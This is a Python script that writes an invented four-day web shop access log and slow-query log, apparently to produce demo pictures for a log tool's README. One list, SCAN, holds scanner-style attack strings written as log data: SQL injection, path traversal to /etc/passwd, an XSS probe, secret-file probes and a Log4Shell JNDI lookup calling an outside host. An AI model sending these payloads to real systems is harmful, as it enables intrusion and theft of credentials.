#!/usr/bin/env python3
"""Writes the invented log for the pictures in README: a small shop, four days, real looking but no real people.

    python3 assets/demo.py target/demo/shop.log          # the whole log
    python3 assets/demo.py target/demo/shop.log --live   # goes on adding lines to it
"""

import math
import os
import random
import sys
import time
from datetime import datetime, timedelta, timezone

RANDOM = random.Random(7)
BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 26_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:145.0) Gecko/20100101 Firefox/145.0",
]
BOTS = [
    ("Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "192.0.2.10", 30),
    ("Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.3; +https://openai.com/gptbot)", "192.0.2.21", 24),
    ("Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; ClaudeBot/1.0; +claudebot@anthropic.com)", "192.0.2.34", 18),
    ("Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)", "192.0.2.48", 14),
    ("Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)", "192.0.2.57", 12),
    ("Mozilla/5.0+(compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)", "192.0.2.63", 10),
]
# address, weight, usual duration in ms, size
PAGES = [
    ("/", 20, 40, 18000), ("/catalog", 16, 90, 42000), ("/catalog/shoes?page={n}", 9, 110, 39000), ("/product/{n}", 22, 70, 26000),
    ("/search?q=boots&page={n}", 8, 340, 31000), ("/cart", 7, 60, 9000), ("/checkout", 3, 420, 12000), ("/login", 3, 120, 7000),
]
API = [
    ("/api/v1/products?limit={n}", 26, 35, 5200), ("/api/v1/prices", 22, 18, 1400), ("/api/v1/stock/{n}", 18, 25, 600),
    ("/api/v1/orders", 10, 210, 2600), ("/api/v1/reports/daily", 2, 1900, 88000),
]
KEYS = [("mobile-app", 40), ("partner-north", 22), ("warehouse", 15), ("partner-east", 9), ("analytics", 5), ("test-stand", 2)]
SCAN = [
    "/.env", "/.git/config", "/wp-login.php", "/wp-includes/css/index.php", "/phpmyadmin/", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
    "/index.php?id=1%27%20UNION%20SELECT%20password%20FROM%20users--", "/download?file=../../../../etc/passwd",
    "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "/?x=${jndi:ldap://198.51.100.200/a}",
]
CLIENTS = [f"203.0.113.{RANDOM.randint(1, 254)}" if i < 60 else f"10.{RANDOM.randint(16, 31)}.{RANDOM.randint(0, 255)}.{RANDOM.randint(1, 254)}" for i in range(4000)]
WEIGHTS = [1 / (i + 6) ** 0.8 for i in range(len(CLIENTS))]


FORMAT = """[[format]]
name = "shop"
line = '$ip - "$apikey" [$time] $duration "$host" "$request" $status $size "$referer" "$ua"'
"""


# the example of the page «Your own tabs»
TAB = """
[[tab]]
name = "API keys"
layout = [["keys", "addresses"], "requests"]
[tab.keys]
table = "apikey"
title = "Keys"
[tab.addresses]
table = "who"
title = "Addresses of {of}"
of = "keys"
[tab.requests]
show = "records"
title = "Requests of {of}"
of = "keys"
"""


# the example of the tab «Queries»: text, weight, usual seconds, rows sent, rows examined
QUERIES = [
    ("SELECT * FROM products WHERE category_id = {n} ORDER BY price LIMIT 40", 30, 0.4, 40, 52000),
    ("SELECT id, total FROM orders WHERE client_id = {n} AND status = 'paid'", 24, 0.25, 12, 31000),
    ("SELECT count(*) FROM order_items WHERE product_id = {n}", 12, 1.1, 1, 840000),
    ("UPDATE stock SET amount = amount - 1 WHERE product_id = {n}", 16, 0.2, 0, 1),
    ("SELECT date(created_at), sum(total) FROM orders GROUP BY date(created_at)", 2, 9.5, 365, 2400000),
    ("DELETE FROM carts WHERE updated_at < now() - interval {n} day", 1, 4.2, 0, 310000),
]


def query(at):
    text, _, usual, sent, examined = pick(QUERIES)
    user, host = RANDOM.choice([("shop", "192.0.2.11"), ("shop", "192.0.2.12"), ("reports", "192.0.2.20")])
    return (
        f"# Time: {at.strftime('%Y-%m-%dT%H:%M:%S.%fZ')}\n# User@Host: {user}[{user}] @  [{host}]  Id: {RANDOM.randint(100, 180):5}\n"
        f"# Query_time: {usual * RANDOM.lognormvariate(0, 0.5):.6f}  Lock_time: {RANDOM.uniform(0, 0.0004):.6f} Rows_sent: {sent}  Rows_examined: {examined}\n"
        f"SET timestamp={int(at.timestamp())};\n{text.replace('{n}', str(RANDOM.randint(1, 400)))};\n"
    )


def pick(rows):
    return RANDOM.choices(rows, [row[1] for row in rows])[0]


def line(at, broken=False):
    kind, key, agent, code = RANDOM.random(), "-", RANDOM.choice(BROWSERS), 200
    client, method = RANDOM.choices(CLIENTS, WEIGHTS)[0], "GET"
    if kind < 0.05:
        agent, client, _ = RANDOM.choices(BOTS, [bot[2] for bot in BOTS])[0]
        url, _, usual, size = pick(PAGES)
    elif kind < 0.056:
        url, usual, size, code = RANDOM.choice(SCAN), 4, 400, RANDOM.choice([404, 404, 403, 400])
        client, agent = RANDOM.choice(["198.51.100.23", "198.51.100.77", "198.51.100.140"]), RANDOM.choice(["curl/8.7.1", "sqlmap/1.9#stable (https://sqlmap.org)", "Mozilla/5.0 zgrab/0.x"])
    elif kind < 0.06:
        url, usual, size, code, method = "/login", 130, 900, 401, "POST"
        client, agent = "198.51.100.91", "python-requests/2.32.5"
    elif kind < 0.5:
        url, _, usual, size = pick(API)
        key, agent = pick(KEYS)[0], RANDOM.choice(["ShopApp/5.2 (iOS)", "ShopApp/5.2 (Android)"])
        method = "POST" if url.endswith("orders") else "GET"
    else:
        url, _, usual, size = pick(PAGES)
        method = "POST" if url == "/checkout" else "GET"
    if code == 200:
        chance = RANDOM.random()
        code = 502 if broken and chance < 0.35 else 500 if chance < 0.004 else 404 if chance < 0.018 else 429 if key == "partner-east" and chance < 0.2 else 304 if chance < 0.12 else 200
    duration = 30 if code == 502 and RANDOM.random() < 0.02 else usual / 1000 * RANDOM.lognormvariate(0, 0.6)
    size = 0 if code == 304 else 560 if code >= 400 else int(size * RANDOM.uniform(0.7, 1.3))
    address = url.replace("{n}", str(RANDOM.randint(1, 40)))
    stamp = at.strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{client} - "{key}" [{stamp}] {duration:.3f} "shop.example" "{method} {address} HTTP/2.0" {code} {size} "-" "{agent}"\n'


def main():
    path = sys.argv[1]
    if "--live" in sys.argv:
        with open(path, "a", buffering=1) as log:
            while True:
                log.write("".join(line(datetime.now(timezone.utc)) for _ in range(RANDOM.randint(4, 12))))
                time.sleep(0.1)
    with open(os.path.join(os.path.dirname(path), ".logutil.toml"), "w") as own:
        own.write(FORMAT + (TAB if "--tab" in sys.argv else ""))
    end = datetime.now(timezone.utc)
    start = end - timedelta(days=4)
    fault = end - timedelta(hours=9)
    with open(path, "w") as log:
        for minute in range(4 * 24 * 60):
            at = start + timedelta(minutes=minute)
            day = 0.55 - 0.45 * math.cos((at.hour + at.minute / 60 - 3) / 24 * 2 * math.pi)
            count = int(170 * day * RANDOM.uniform(0.85, 1.15) * (0.7 if at.weekday() > 4 else 1))
            broken = fault <= at < fault + timedelta(minutes=40)
            for second in sorted(RANDOM.uniform(0, 60) for _ in range(count)):
                log.write(line(at + timedelta(seconds=second), broken))
    if "--tab" in sys.argv:
        with open(os.path.join(os.path.dirname(path), "queries.log"), "w") as log:
            log.write("".join(query(start + timedelta(seconds=i * 230)) for i in range(1500)))


main()
